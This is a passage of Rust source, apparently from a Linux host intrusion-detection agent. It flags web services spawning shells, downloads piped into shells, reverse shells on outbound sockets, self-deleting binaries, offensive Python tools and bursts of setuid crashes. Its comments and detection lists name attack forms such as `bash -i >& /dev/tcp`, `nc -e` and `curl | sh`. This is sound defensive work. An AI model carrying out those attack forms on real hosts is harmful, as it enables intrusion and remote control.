            out.push(deleted_exe(p));
        }
        if let Some(sev) = suspicious_path(&p.exe) {
            out.push(
                base("proc.suspicious_path", sev, format!("Program running from a temp location: {}", p.exe), p)
                    .detail("The executable lives in a world-writable or temporary directory, where dropped payloads typically land."),
            );
        }
        // Linux only so far: elsewhere neither the places nor the services'
        // habits have been looked at.
        if cfg!(any(target_os = "linux", test)) {
            if hidden_in_system(&p.exe) {
                out.push(
                    base("proc.hidden_exe", Severity::High, format!("Hidden program among system files: {}", p.exe), p)
                        .detail("The program has a hidden name, or lies in a hidden directory, under a system directory. Packages put their programs where they can be seen; rootkits and backdoors hide theirs like this."),
                );
            }
            let service = || {
                let near = 0..ancestors.len().min(2);
                Some(ancestors[near.into_iter().find(|i| service_at(*i).is_some())?])
            };
            // A script's own path can be allowed too: its interpreter's is
            // everyone's.
            let allowed = |f: &String| {
                let paths = &cfg.allow.process_paths;
                !f.contains("/../") && paths.iter().any(|a| below(f, a, cfg!(windows)))
            };
            let dropped = dropped_file(p).filter(|f| !allowed(f));
            if let Some((file, s)) = dropped.and_then(|f| Some((f, service()?))) {
                out.push(service_dropped(p, s, &file, &listed_as(s)[0]));
            }
        }
    }
    out
}

/// An attack tool that is a script, given to Python.
fn tool_script(p: &ProcInfo) -> Option<Finding> {
    // (Started by itself, a script gives the process its name.)
    let python = |n: &str| match n {
        "py" => "python".to_string(),
        n => n.to_string(),
    };
    let args = arguments(p);
    let names = [&*p.name, program_name(&p.exe)].map(|n| python(&norm_name(n)));
    let file = names
        .iter()
        .filter(|n| shells::versioned(n, "python"))
        .find_map(|n| match runs(n, &args) {
            Some(Runs::Script(s)) => Some(s),
            _ => None,
        })?;
    let script = basename(file).to_ascii_lowercase();
    // `user:password@host`, or a hash in place of the password. (Not
    // `mailto:a@example.com`, nor the `--smtp=a:b@example.com` of others.)
    let target = |a: &str| {
        let other = a.starts_with('-') || a.contains("://") || a.starts_with("mailto:");
        let parts = a.split_once('@').filter(|_| !other);
        parts.is_some_and(|(who, host)| who.contains(':') && !host.is_empty())
    };
    let fits = args
        .iter()
        .any(|a| a.eq_ignore_ascii_case("-hashes") || target(a));
    let sure = SCRIPTS_HIGH.contains(&script.as_str());
    if !sure && !SCRIPTS_MEDIUM.contains(&script.as_str()) {
        return None;
    }
    let title = format!(
        "Offensive security tool running: {} (pid {})",
        script, p.pid
    );
    let severity = if sure || fits {
        Severity::High
    } else {
        Severity::Medium
    };
    let mut f = base("proc.attack_tool", severity, title, p)
        .detail("Python runs a script with the name of a well-known offensive security tool. It is used to take over other machines with passwords or hashes that were stolen.");
    if !sure {
        f = f.key(same_key(&[
            "script",
            &same_program(file),
            severity.as_str(),
        ]));
        f.detail
            .push_str(" It may also be a script of your own: the same file of the same user is reported once.");
    }
    Some(f.ev("script", file))
}

fn service_shell(
    p: &ProcInfo,
    service: &ProcInfo,
    is: Service,
    command: Result<String, String>,
    names: &[String],
    direct: bool,
    cfg: &Config,
) -> Finding {
    // Which command it was will never be known. Where the service is expected
    // to run some, that is no reason to cut the host off.
    let linux = cfg!(any(target_os = "linux", test));
    let service_name = names[0].as_str();
    let known = |n: &String| shells::unread_but_likely_known(p, n, direct, cfg);
    let unknown = linux && names.iter().any(known);
    let doubt = is.doubt.filter(|_| is.web);
    let sev = if is.web && !unknown && doubt.is_none() {
        Severity::Critical
    } else {
        Severity::High
    };
    let mut f = base("proc.service_shell", sev, format!("{} spawned a shell: {} (pid {})", service.name, p.name, p.pid), p)
        .detail(format!(
            "The service process '{}' (pid {}) started the shell '{}'. Network services do not normally start shells; this usually means remote code execution or a web shell. Some applications do run commands this way: the evidence shows which one this was.",
            service.name, service.pid, p.name
        ))
        .ev("service", &service.name)
        .ev("service_pid", service.pid)
        .ev("service_exe", &service.exe)
        .ev("service_cmdline", crate::util::clip(&service.cmdline, 300));
    if let Some(doubt) = doubt {
        f.detail
            .push_str(&format!(" This is rated high, not critical. {}.", doubt));
        f = f.ev("doubt", doubt);
    }
    if let Some(ran) = p
        .shell
        .as_deref()
        .map(|s| &s.ended_after)
        .filter(|r| !r.is_empty())
    {
        f = f.ev("ran", crate::util::clip(&ran.replace('\n', ", "), 1000));
    }
    if unknown {
        // On a busy site this is one alert per `alert.dedup_secs`, not one
        // for every such shell; the log has them all.
        f = f.key(format!("unread|{}", service_name));
        f.detail.push_str(" It ended before its command could be read. It may have been a command this service is known to run (one in allow.service_shells, or PHP's mail()), so the host is not contained for it.");
    }
    if !linux {
        return f;
    }
    f.next_steps = super::playbook::steps("proc.service_shell")
        .iter()
        .map(|s| s.to_string())
        .collect();
    let step = match command {
        Ok(c) => {
            // Longer than this, the entry would be cut where it is shown.
            let entry = shells::entry_for(service_name, &c).filter(|e| e.len() <= 1000);
            f = f.ev("command", crate::util::clip(&c, 1000));
            match entry {
                Some(e) => {
                    let short = e.len() <= 160;
                    f = f.ev("allow_entry", &e);
                    let what = "Only if you know the application runs exactly this command, add to agent.toml and restart the agent";
                    if short {
                        format!("{}:\n{}", what, e)
                    } else {
                        format!("{}: the text of `allow_entry` in the evidence.", what)
                    }
                }
                None => "If the application is known to run this command, put it in a script and allow that (docs/RULES.md, \"Applications that run commands\").".into(),
            }
        }
        Err(why) if unknown => {
            f = f.ev("not_allowable", &why);
            "Look at the service's access log for this moment: a page known to send mail or to run one of the allowed commands explains it, anything else does not.".into()
        }
        Err(why) => {
            f = f.ev("not_allowable", &why);
            format!("This shell cannot be allow-listed: {}.", why)
        }
    };
    f.next_steps.push(step);
    f
}

/// A shell the configuration expects. Recorded, below what alerts by default.
fn allowed_shell(p: &ProcInfo, service: &ProcInfo, by: &str) -> Finding {
    base(shells::ALLOWED_RULE, Severity::Low, format!("{} ran an allowed command through a shell: {} (pid {})", service.name, p.name, p.pid), p)
        // Per entry, not per process: a busy site does this all day.
        .key(by)
        .detail("The command is one this service is allowed to run, so it is only recorded. What it starts is still judged by every rule.")
        .ev("allowed_by", crate::util::clip(by, 1000))
        .ev("service", &service.name)
        .ev("service_pid", service.pid)
}

/// The program's file was deleted while it runs, and it is not a system
/// directory, where package upgrades replace binaries under running programs.
fn deleted_outside_system(exe: &str) -> bool {
    exe.ends_with(" (deleted)")
        && !memory::is(exe)
        && !["/usr/", "/bin/", "/sbin/", "/lib", "/opt/", "/snap/"]
            .iter()
            .any(|d| exe.starts_with(d))
}

fn deleted_exe(p: &ProcInfo) -> Finding {
    base("proc.deleted_exe", Severity::High, format!("Running from a deleted binary: {} (pid {})", p.name, p.pid), p)
        .detail("The executable was deleted from disk after it started and it does not live in a system directory. Malware commonly deletes itself after launch.")
}

/// One end of a pipe: a program that may send code, or one that runs what it
/// is sent.
#[derive(Clone, Debug)]
struct PipeEnd {
    /// The kernel's number for the pipe, the same at both ends.
    pipe: u64,
    p: ProcInfo,
    parent_start: u64,
    at: Instant,
}

/// Programs that fetch or decode.
const SENDERS: &[&str] = &["curl", "wget", "base64", "openssl", "xxd"];

/// Which of its descriptors says whether this program is part of
/// `curl ... | sh`: output of a sender, input of a shell or interpreter.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
fn pipe_fd(name: &str) -> Option<u8> {
    if SENDERS.contains(&name) {
        return Some(1);
    }
    runs(name, &[]).map(|_| 0)
}

/// A shell or an interpreter told to run whatever arrives on its input.
fn runs_its_input(p: &ProcInfo) -> bool {
    !p.cmdline.is_empty() && runs(&norm_name(&p.name), &arguments(p)) == Some(Runs::Stdin)
}

/// Downloads and decoded data piped into a shell, found by the pipe itself:
/// a pipeline typed at a prompt or inside a script is in no command line.
#[derive(Default)]
struct Pipes {
    senders: VecDeque<PipeEnd>,
    readers: VecDeque<PipeEnd>,
}

impl Pipes {
    /// The two ends can be reported in either order, and a pass apart.
    const KEEP: Duration = Duration::from_secs(60);
    const MAX: usize = 1024;

    fn note(&mut self, p: &ProcInfo, parent: Option<&ProcInfo>, pipe: u64, now: Instant) {
        let name = norm_name(&p.name);
        let ends = if SENDERS.contains(&name.as_str()) {
            &mut self.senders
        } else if runs_its_input(p) {
            &mut self.readers
        } else {
            return;
        };
        ends.retain(|e| (e.p.pid, e.p.start, e.pipe) != (p.pid, p.start, pipe));
        if ends.len() >= Self::MAX {
            ends.pop_front();
        }
        ends.push_back(PipeEnd {
            pipe,
            p: brief(p),
            parent_start: parent.map_or(0, |a| a.start),
            at: now,
        });
    }

    fn joined(&mut self, cfg: &Config, now: Instant) -> Vec<Finding> {
        for ends in [&mut self.senders, &mut self.readers] {
            ends.retain(|e| now.duration_since(e.at) <= Self::KEEP);
        }
        let senders: HashMap<u64, &PipeEnd> = self.senders.iter().map(|s| (s.pipe, s)).collect();
        let mut out = Vec::new();
        self.readers.retain(|r| match senders.get(&r.pipe) {
            Some(s) => {
                if !allowed(&r.p, cfg) && !allowed(&s.p, cfg) {
                    out.push(piped_shell(r, &s.p));
                }
                false
            }
            None => true,
        });
        out
    }
}

/// What is kept of a process for a later pass.
fn brief(p: &ProcInfo) -> ProcInfo {
    ProcInfo {
        cmdline: crate::util::clip(&p.cmdline, 512),
        shell: None,
        ..p.clone()
    }
}

fn piped_shell(reader: &PipeEnd, sender: &ProcInfo) -> Finding {
    let p = &reader.p;
    let what = match norm_name(&sender.name).as_str() {
        "curl" | "wget" => "A download",
        _ => "Decoded data",
    };
    // One pipeline, or a script with several: one report.
    let key = match (p.ppid, reader.parent_start) {
        (0 | 1, _) | (_, 0) => format!("{}|{}", p.pid, p.start),
        (parent, start) => format!("{}|{}", parent, start),
    };
    base("proc.piped_shell", Severity::High, format!("{} runs what {} sends it (pid {})", p.name, sender.name, p.pid), p)
        .key(key)
        .detail(format!(
            "{} was piped straight into '{}', which runs whatever it reads: the output of '{}' (pid {}) and the input of '{}' (pid {}) are the same pipe. Intruders fetch their next stage this way and leave no file. Installers do it too (nvm, rustup, Tripvex's own): the sender's command line shows where it came from.",
            what, p.name, sender.name, sender.pid, p.name, p.pid
        ))
        .ev("sender", &sender.name)
        .ev("sender_pid", sender.pid)
        .ev("sender_cmdline", &sender.cmdline)
}

/// The miners and bots a `pkill` or `killall` is told to kill. `pgrep` with
/// the same names only looks for them, as rootkit scanners do. On Debian
/// `pkill` is a link to it, so what it was called as decides.
fn rivals_killed(p: &ProcInfo) -> Vec<&'static str> {
    let c = p.cmdline.to_ascii_lowercase();
    let mut words = c.split_whitespace();
    let program = words.next().map_or("", basename);
    if !matches!(program, "pkill" | "killall") {
        return Vec::new();
    }
    // Signal 0 only asks whether there is one.
    if words.any(|w| w == "-0") {
        return Vec::new();
    }
    let word = |name: &str| {
        let part = |ch: Option<char>| ch.is_some_and(char::is_alphanumeric);
        c.match_indices(name).any(|(i, _)| {
            !part(c[..i].chars().next_back()) && !part(c[i + name.len()..].chars().next())
        })
    };
    RIVALS.iter().copied().filter(|n| word(n)).collect()
}

/// Who told `pkill` to: `sudo pkill ...` in a script has a sudo of its own.
fn killer<P: std::borrow::Borrow<ProcInfo>>(ancestors: &[P]) -> Option<usize> {
    let sudo = |p: &ProcInfo| matches!(norm_name(&p.name).as_str(), "sudo" | "doas");
    ancestors.iter().position(|a| !sudo(a.borrow()))
}

/// The process that a finding made only by the next pass, from several starts
/// together, may name because of this one; and its parents.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub(super) fn named_later(c: &Captured) -> Option<(&ProcInfo, &[ProcInfo])> {
    if c.pipe.is_some() && runs_its_input(&c.p) {
        return Some((&c.p, &c.ancestors));
    }
    if rivals_killed(&c.p).is_empty() {
        return None;
    }
    let i = killer(&c.ancestors)?;
    Some((&c.ancestors[i], &c.ancestors[i + 1..]))
}

#[derive(Clone, Debug)]
struct Kill {
    by: ProcInfo,
    name: &'static str,
    at: Instant,
}

/// Who killed which miners and bots lately.
#[derive(Default)]
struct Kills(VecDeque<Kill>);

impl Kills {
    const WITHIN: Duration = Duration::from_secs(30);
    const NAMES: usize = 3;
    const MAX: usize = 1024;

    fn note(&mut self, p: &ProcInfo, ancestors: &[&ProcInfo], cfg: &Config, now: Instant) {
        let names = rivals_killed(p);
        if names.is_empty() || allowed(p, cfg) {
            return;
        }
        let by = killer(ancestors)
            .map(|i| brief(ancestors[i]))
            .unwrap_or(ProcInfo {
                pid: if ancestors.is_empty() { p.ppid } else { 0 },
                user: p.user.clone(),
                ..Default::default()
            });
        // Gone, or left to init with everyone else's.
        if by.pid <= 1 || allowed(&by, cfg) {
            return;
        }
        for name in names {
            if self.0.len() >= Self::MAX {
                self.0.pop_front();
            }
            self.0.push_back(Kill {
                by: by.clone(),
                name,
                at: now,
            });
        }
    }

    fn judged(&mut self, now: Instant) -> Vec<Finding> {
        self.0.retain(|k| now.duration_since(k.at) <= Self::WITHIN);
        let mut by: HashMap<u32, BTreeSet<&'static str>> = HashMap::new();
        for k in &self.0 {
            by.entry(k.by.pid).or_default().insert(k.name);
        }
        by.retain(|_, names| names.len() >= Self::NAMES);
        let mut out = Vec::new();
        for (pid, names) in by {
            // The fullest description there is of it.
            let who = self.0.iter().filter(|k| k.by.pid == pid);
            if let Some(k) = who.max_by_key(|k| k.by.start) {
                out.push(kills_rivals(&k.by, &names));
            }
            self.0.retain(|k| k.by.pid != pid);
        }
        out
    }
}

fn kills_rivals(by: &ProcInfo, names: &BTreeSet<&'static str>) -> Finding {
    let list = names.iter().copied().collect::<Vec<_>>().join(", ");
    let who = if by.name.is_empty() {
        "A process".to_string()
    } else {
        by.name.clone()
    };
    base("proc.kills_rivals", Severity::High, format!("{} (pid {}) kills other malware by name: {}", who, by.pid, list), by)
        .detail("Within half a minute one process told pkill or killall to end several known cryptominers and bots. Mining malware does this first, to have the machine to itself. A clean-up script written after an infection looks the same.")
        .ev("killed", list)
}

/// Crashes of one setuid program, started by one user.
#[derive(Default)]
struct Crashes {
    /// When, by the kernel's clock: milliseconds since 1970.
    recent: VecDeque<u64>,
    /// When a single one was last reported.
    told: Option<u64>,
}

const CRASH_WINDOW_MS: u64 = 60_000;
const CRASHES: usize = 3;

fn signal_name(sig: u32) -> &'static str {
    match sig {
        4 => "SIGILL",
        5 => "SIGTRAP",
        6 => "SIGABRT",
        7 => "SIGBUS",
        11 => "SIGSEGV",
        _ => "signal",
    }
}

fn suid_crash(e: &super::audit::Event, sig: u32, uid: u32, count: usize) -> Finding {
    let p = &e.proc;
    let program = if p.exe.is_empty() { &p.name } else { &p.exe };
    let burst = count >= CRASHES;
    let mut f = if burst {
        base("proc.suid_crash", Severity::High, format!("{} keeps crashing, started by {}", program, p.user), p)
            .key(format!("burst|{}|{}", program, uid))
            .detail(format!(
                "A program that runs as root for whoever starts it crashed {} times within a minute, started by '{}'. Attempts to become root through a flaw in such a program look like this, and the next one may succeed. An update that broke the program does too: then it crashes for everyone.",
                count, p.user
            ))
    } else {
        base("proc.suid_crash", Severity::Low, format!("{} crashed, started by {}", program, p.user), p)
            .key(format!("one|{}|{}", program, uid))
            .detail("A program that runs as root for whoever starts it crashed. One crash is mostly an ordinary fault; several in a row are reported as high.")
    };
    f = f
        .ev("signal", format!("{} ({})", signal_name(sig), sig))
        .ev("crashes", count);
    if let Some(a) = &e.parent {
        f = f
            .ev("parent", &a.name)
            .ev("parent_cmdline", crate::util::clip(&a.cmdline, 300));
    }
    f
}

#[derive(Default)]
pub struct ProcMon {
    /// (pid, start) -> the program it was running when last looked at. A
    /// process can wait and then exec something else.
    seen: HashMap<(u32, u64), Option<Program>>,
    /// Shells already reported for talking over a network connection.
    socket_shells: HashSet<(u32, u64)>,
    /// Processes already judged while running from a deleted binary.
    deleted: HashSet<(u32, u64)>,
    /// What allows a shell -> when that was last reported, and how often it
    /// was used since. One entry per configured command.
    allowed_shells: HashMap<String, (std::time::Instant, u64)>,
    pipes: Pipes,
    kills: Kills,
    /// (program, uid) -> its crashes.
    crashes: HashMap<(String, u32), Crashes>,
    memory: memory::Judged,
}

/// An allowed command is reported when first used, then this often.
const ALLOWED_AGAIN: std::time::Duration = std::time::Duration::from_secs(3600);

/// The program a process is running: the file itself (device, inode) and the
/// process name. Not its path, which also changes when a package upgrade
/// replaces the file under a running process.
pub(crate) type Program = (u64, u64, String);

#[cfg(target_os = "linux")]
fn program(p: &ProcInfo) -> Option<Program> {
    let path = std::ffi::CString::new(format!("/proc/{}/exe", p.pid)).ok()?;
    // What the kernel knows already, without asking a file server: a program
    // on a dead network mount must not hang the scan.
    // SAFETY: an all-zero statx is valid, and the call only writes to it.
    let mut st: libc::statx = unsafe { std::mem::zeroed() };
    // SAFETY: a NUL-terminated path and a valid out pointer.
    // (The system call itself: where the kernel lacks it, musl's wrapper
    // tries something else and returns an unrelated error.)
    let rc = unsafe {
        libc::syscall(
            libc::SYS_statx,
            libc::AT_FDCWD,
            path.as_ptr(),
            libc::AT_STATX_DONT_SYNC,
            libc::STATX_INO,
            &mut st as *mut libc::statx,
        )
    };
    if rc != 0 {
        // Before Linux 4.11, or where a filter refuses it: go by the path.
        // Otherwise (a zombie) nothing is known, and nothing has changed.
        let e = std::io::Error::last_os_error().raw_os_error();
        if !matches!(e, Some(libc::ENOSYS) | Some(libc::EPERM)) {
            return None;
        }
        let exe = std::fs::read_link(format!("/proc/{}/exe", p.pid)).ok()?;
        return Some(program_by_path(&exe.to_string_lossy(), &p.name));
    }
    let dev = (u64::from(st.stx_dev_major) << 32) | u64::from(st.stx_dev_minor);
    Some((dev, st.stx_ino, norm_name(&p.name)))
}

/// The program by its path; a file replaced under it is still the same.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
fn program_by_path(exe: &str, name: &str) -> Program {
    use std::hash::{Hash, Hasher};
    let exe = exe
        .trim_end_matches(" (deleted)")
        .trim_end_matches(".dpkg-tmp");
    let mut h = std::collections::hash_map::DefaultHasher::new();
    exe.hash(&mut h);
    (u64::MAX, h.finish(), norm_name(name))
}

#[cfg(not(target_os = "linux"))]
fn program(_p: &ProcInfo) -> Option<Program> {
    None
}

/// Can `a` have started something at `time`? Windows keeps the number of a
/// parent that is gone, and gives it to somebody else. (0: not known.)
pub(super) fn before(a: &ProcInfo, time: u64) -> bool {
    a.start == 0 || time == 0 || a.start <= time + 5
}

/// Does this file lie below a path of `allow.process_paths`? Paths have no
/// case on Windows.
fn below(path: &str, allowed: &str, windows: bool) -> bool {
    path.starts_with(allowed)
        || windows
            && path
                .to_lowercase()
                .starts_with(allowed.to_lowercase().as_str())
}

impl ProcMon {
    /// Evaluate processes that appeared since the previous pass, and those
    /// the kernel reported starting in between (`captured`), which may
    /// already have exited.
    pub fn scan(
        &mut self,
        cfg: &Config,
        procs: &mut [ProcInfo],
        captured: Vec<Captured>,
    ) -> Vec<Finding> {
        #[allow(unused_mut)]
        let mut out = self.scan_asking(cfg, procs, &captured, program, started_by, memory::now);
        #[cfg(target_os = "linux")]
        out.extend(self.socket_scan(cfg, procs, outbound_tcp_stdio));
        out
    }

    #[cfg(test)]
    fn scan_with(
        &mut self,
        cfg: &Config,
        procs: &mut [ProcInfo],
        captured: &[Captured],
        program: impl Fn(&ProcInfo) -> Option<Program>,
    ) -> Vec<Finding> {
        let system = |_: &ProcInfo| StartedBy::System;
        self.scan_asking(cfg, procs, captured, program, system, |_| {
            memory::Now::Alone
        })
    }

    fn scan_asking(
        &mut self,
        cfg: &Config,
        procs: &mut [ProcInfo],
        captured: &[Captured],
        program: impl Fn(&ProcInfo) -> Option<Program>,
        started_by: impl Fn(&ProcInfo) -> StartedBy,
        in_memory: impl Fn(&ProcInfo) -> memory::Now,
    ) -> Vec<Finding> {
        let me = std::process::id();
        let looked = Instant::now();
        let mut out = Vec::new();
        // Looked at when they started; the same program need not be again.
        let mut started: HashMap<(u32, u64), Option<Program>> = HashMap::new();
        let mut files: HashSet<(u32, u64, &str)> = HashSet::new();
        for c in captured {
            if c.p.pid == me || c.p.ppid == me || c.ancestors.iter().any(|a| a.pid == me) {
                continue;
            }
            let id = (c.p.pid, c.p.start);
            let mut found = evaluate_captured(c, cfg);
            let unsure = c.memory == memory::Start::Unsure;
            self.memory.note(id, &mut found, unsure);
            #[cfg(target_os = "linux")]
            self.memory.started(&c.p, &c.memory);
            out.append(&mut found);
            if deleted_outside_system(&c.p.exe) {
                self.deleted.insert((c.p.pid, c.p.start));
            }
            if let Some(remote) = &c.socket {
                if self.socket_shells.insert((c.p.pid, c.p.start)) && !allowed(&c.p, cfg) {
                    out.push(socket_shell(&c.p, remote));
                }
            }
            let ancestors: Vec<&ProcInfo> = c.ancestors.iter().collect();
            if let Some(pipe) = c.pipe {
                self.pipes
                    .note(&c.p, ancestors.first().copied(), pipe, looked);
            }
            self.kills.note(&c.p, &ancestors, cfg, looked);
            started.insert((c.p.pid, c.p.start), c.program.clone());
            files.insert((c.p.pid, c.p.start, &c.p.exe));
        }
        let mut now = HashMap::with_capacity(procs.len());
        let mut fresh = Vec::new();
        for (i, p) in procs.iter().enumerate() {
            let id = (p.pid, p.start);
            let new = program(p);
            let old = self.seen.get(&id);
            let mut known = match (old, &new) {
                (None, _) => false,
                (Some(Some(o)), Some(n)) => o == n,
                _ => true,
            };
            if let Some(at_start) = started.get(&id) {
                // No program: the kernel only told that a file was opened to be
                // run, so go by its path. It does not tell that of a file in
                // memory, or on a disk mounted since the agent started, and a
                // process can go on to run one of those.
                let exe = p.exe.trim_end_matches(" (deleted)");
                let judged = at_start.is_none()
                    && (exe.is_empty() || files.contains(&(p.pid, p.start, exe)));
                known = known || judged || at_start == &new || new.is_none();
            }
            let keep = new.or_else(|| old.cloned().flatten());
            now.insert(id, keep);
            if !known && p.pid != me && p.ppid != me {
                fresh.push(i);
            }
        }
        for &i in &fresh {
            fill_cmdline(&mut procs[i]);
            fill_shell(&mut procs[i]);
        }
        // Some of these ended in this moment, before the kernel's report of
        // their start was taken up.
        #[cfg(target_os = "linux")]
        {
            let some: HashSet<usize> = fresh.iter().copied().collect();
            let new = procs.iter_mut().enumerate();
            super::kevents::note_programs(
                new.filter(|(i, _)| some.contains(i)).map(|(_, p)| p),
                cfg,
            );
        }
        let by_pid: HashMap<u32, &ProcInfo> = procs.iter().map(|p| (p.pid, p)).collect();
        // (One that was there at the last pass began before: the clock was set.)
        let reused = |child: &ProcInfo, a: &ProcInfo| {
            cfg!(windows) && !before(a, child.start) && !self.seen.contains_key(&(a.pid, a.start))
        };
        let above = |p: &ProcInfo| {
            let mut ancestors = Vec::new();
            let mut child = p;
            let mut cur = p.ppid;
            for _ in 0..3 {
                match by_pid.get(&cur) {
                    Some(a) if a.pid != p.pid && a.pid != 0 && !reused(child, a) => {
                        ancestors.push(*a);
                        (cur, child) = (a.ppid, *a);
                    }
                    _ => break,
                }
            }
            ancestors
        };
        for &i in &fresh {
            let p = &procs[i];
            let ancestors = above(p);
            if ancestors.iter().any(|a| a.pid == me) {
                continue;
            }
            if deleted_outside_system(&p.exe) {
                self.deleted.insert((p.pid, p.start));
            }
            let by = services_started_by(ancestors.iter().copied(), cfg, &started_by);
            let mut found = evaluate_by(p, &ancestors, &by, cfg);
            let unsure = memory::is(&p.exe) && in_memory(p) != memory::Now::Alone;
            self.memory.note((p.pid, p.start), &mut found, unsure);
            out.append(&mut found);
            #[cfg(target_os = "linux")]
            if let Some(pipe) = pipe_of_running(p) {
                self.pipes.note(p, ancestors.first().copied(), pipe, looked);
            }
            self.kills.note(p, &ancestors, cfg, looked);
        }
        let again = |i: usize| match fresh.contains(&i) {
            true => Vec::new(), // just done
            false => {
                let ancestors = above(&procs[i]);
                let by = services_started_by(ancestors.iter().copied(), cfg, &started_by);
                evaluate_by(&procs[i], &ancestors, &by, cfg)
            }
        };
        out.extend(self.memory.settle(cfg, procs, &in_memory, again));
        // Once all are known: either end of a pipe can come first.
        out.extend(self.pipes.joined(cfg, looked));
        out.extend(self.kills.judged(looked));
        // A program can delete its own file after it was first looked at
        // (malware often does, right after it starts): check every running
        // one on every pass, and report each once.
        self.deleted.retain(|id| now.contains_key(id));
        let gone: Vec<usize> = procs
            .iter()
            .enumerate()
            .filter(|(_, p)| {
                p.pid != me
                    && p.ppid != me
                    && deleted_outside_system(&p.exe)
                    && !self.deleted.contains(&(p.pid, p.start))
            })
            .map(|(i, _)| i)
            .collect();
        for i in gone {
            self.deleted.insert((procs[i].pid, procs[i].start));
            if !allowed(&procs[i], cfg) {
                fill_cmdline(&mut procs[i]);
                out.push(deleted_exe(&procs[i]));
            }
        }
        self.seen = now;
        self.quieten(out, std::time::Instant::now())
    }

    /// A site that sends mail or resizes pictures all day must not fill the
    /// log: each allowed command once an hour, with how often it was used.
    fn quieten(&mut self, found: Vec<Finding>, now: std::time::Instant) -> Vec<Finding> {
        found
            .into_iter()
            .filter_map(|f| {
                if f.rule != shells::ALLOWED_RULE {
                    return Some(f);
                }
                match self.allowed_shells.get_mut(&f.key) {
                    Some((at, more)) if now.duration_since(*at) < ALLOWED_AGAIN => {
                        *more += 1;
                        None
                    }
                    seen => {
                        let more = seen.map_or(0, |(_, n)| *n);
                        self.allowed_shells.insert(f.key.clone(), (now, 0));
                        Some(if more > 0 {
                            f.ev("times_since_last_report", more)
                        } else {
                            f
                        })
                    }
                }
            })
            .collect()
    }

    /// Setuid programs that crashed, as audit reported it. A single crash is
    /// only recorded, at most once a minute for each program and user.
    pub fn scan_crashes(&mut self, cfg: &Config, events: &[super::audit::Event]) -> Vec<Finding> {
        let mut found: Vec<((String, u32), Finding)> = Vec::new();
        for e in events {
            let super::audit::Kind::Crash { sig, uid, ms } = e.kind else {
                continue;
            };
            if allowed(&e.proc, cfg) {
                continue;
            }
            let program = if e.proc.exe.is_empty() {
                &e.proc.name
            } else {
                &e.proc.exe
            };
            let key = (program.clone(), uid);
            let near = |t: u64| ms.abs_diff(t) <= CRASH_WINDOW_MS;
            if self.crashes.len() >= 256 && !self.crashes.contains_key(&key) {
                self.crashes
                    .retain(|_, c| c.recent.back().is_some_and(|t| near(*t)));
                if self.crashes.len() >= 256 {
                    self.crashes.clear();
                }
            }
            let c = self.crashes.entry(key.clone()).or_default();
            c.recent.retain(|t| near(*t));
            if c.recent.len() >= 1000 {
                c.recent.pop_front();
            }
            c.recent.push_back(ms);
            if c.recent.len() < CRASHES {
                if c.told.is_some_and(near) {
                    continue;
                }
                c.told = Some(ms);
            }
            // One report for each in a pass, the last one.
            found.retain(|(k, _)| *k != key);
            found.push((key, suid_crash(e, sig, uid, c.recent.len())));
        }
        found.into_iter().map(|(_, f)| f).collect()
    }

    /// Every running shell whose input or output is a connection it made
    /// out to another machine: `bash -i >& /dev/tcp/...`, `nc -e`, or a
    /// script that hands a socket to `/bin/sh`. Checked on every pass, not
    /// only for new processes: a shell can redirect itself (`exec`).
    #[cfg_attr(not(target_os = "linux"), allow(dead_code))]
    fn socket_scan(
        &mut self,
        cfg: &Config,
        procs: &[ProcInfo],
        check: impl Fn(u32) -> Option<String>,
    ) -> Vec<Finding> {
        let me = std::process::id();
        let mut out = Vec::new();
        let alive: HashSet<(u32, u64)> = procs.iter().map(|p| (p.pid, p.start)).collect();
        self.socket_shells.retain(|id| alive.contains(id));
        let by_pid: HashMap<u32, &ProcInfo> = procs.iter().map(|p| (p.pid, p)).collect();
        for p in procs {
            let id = (p.pid, p.start);
            if p.pid == me
                || p.ppid == me
                || !is_shell(&norm_name(&p.name))
                || self.socket_shells.contains(&id)
            {
                continue;
            }
            if let Some(remote) = check(p.pid) {
                self.socket_shells.insert(id);
                // The shells a reverse shell starts (its profile, its
                // commands) inherit the connection: one report, for the top.
                let parent_too = by_pid.get(&p.ppid).is_some_and(|a| {
                    is_shell(&norm_name(&a.name))
                        && check(a.pid).as_deref() == Some(remote.as_str())
                });
                if !parent_too && !allowed(p, cfg) {
                    out.push(socket_shell(p, &remote));
                }
            }
        }
        out
    }
}

/// A shell on a connection, unless its parent is a shell on the same one
/// (then that parent is the one to report).
#[cfg(target_os = "linux")]
fn top_socket_shell(p: &ProcInfo, ancestors: &[ProcInfo]) -> Option<String> {
    if !is_shell(&norm_name(&p.name)) {
        return None;
    }
    let remote = outbound_tcp_stdio(p.pid)?;
    let parent_too = ancestors.first().is_some_and(|a| {
        is_shell(&norm_name(&a.name))
            && outbound_tcp_stdio(a.pid).as_deref() == Some(remote.as_str())
    });
    (!parent_too).then_some(remote)
}

/// A process the kernel reported starting, as it was at that moment.
#[derive(Clone, Debug)]
pub struct Captured {
    /// Reported by fanotify as its program was opened, not by the connector.
    /// A shell is reported by both, where there are both.
    pub opened: bool,
    pub p: ProcInfo,
    /// Parent, grandparent, great-grandparent, as far as they were alive.
    pub ancestors: Vec<ProcInfo>,
    /// Who started each of those that are services.
    pub started_by: Vec<StartedBy>,
    pub(crate) program: Option<Program>,
    /// A shell started talking to this remote address over its stdio.
    pub socket: Option<String>,
    /// The pipe a program that fetches or decodes writes to, or the one a
    /// shell or interpreter reads from.
    pub pipe: Option<u64>,
    /// What is known about a program that ran from memory.
    pub memory: memory::Start,
}

#[cfg(target_os = "linux")]
impl Captured {
    /// Ask while the services above it are still there.
    pub fn ask_who_started(&mut self, cfg: &Config) {
        self.started_by = services_started_by(self.ancestors.iter(), cfg, started_by);
    }
}

/// The pipe behind a descriptor of a process, by the kernel's number.
#[cfg(target_os = "linux")]
pub(super) fn pipe_at(pid: u32, fd: u8) -> Option<u64> {
    let l = std::fs::read_link(format!("/proc/{}/fd/{}", pid, fd)).ok()?;
    let l = l.to_str()?;
    l.strip_prefix("pipe:[")?.strip_suffix(']')?.parse().ok()
}

/// The same for a process found running, not reported as it started.
#[cfg(target_os = "linux")]
fn pipe_of_running(p: &ProcInfo) -> Option<u64> {
    let pipe = pipe_at(p.pid, pipe_fd(&norm_name(&p.name))?)?;
    // `curl ... | while read x` at a prompt: the loop runs in a copy of the
    // shell, which looks like a shell reading its commands from the pipe.
    let stat = crate::util::read_lossy(format!("/proc/{}/stat", p.pid))?;
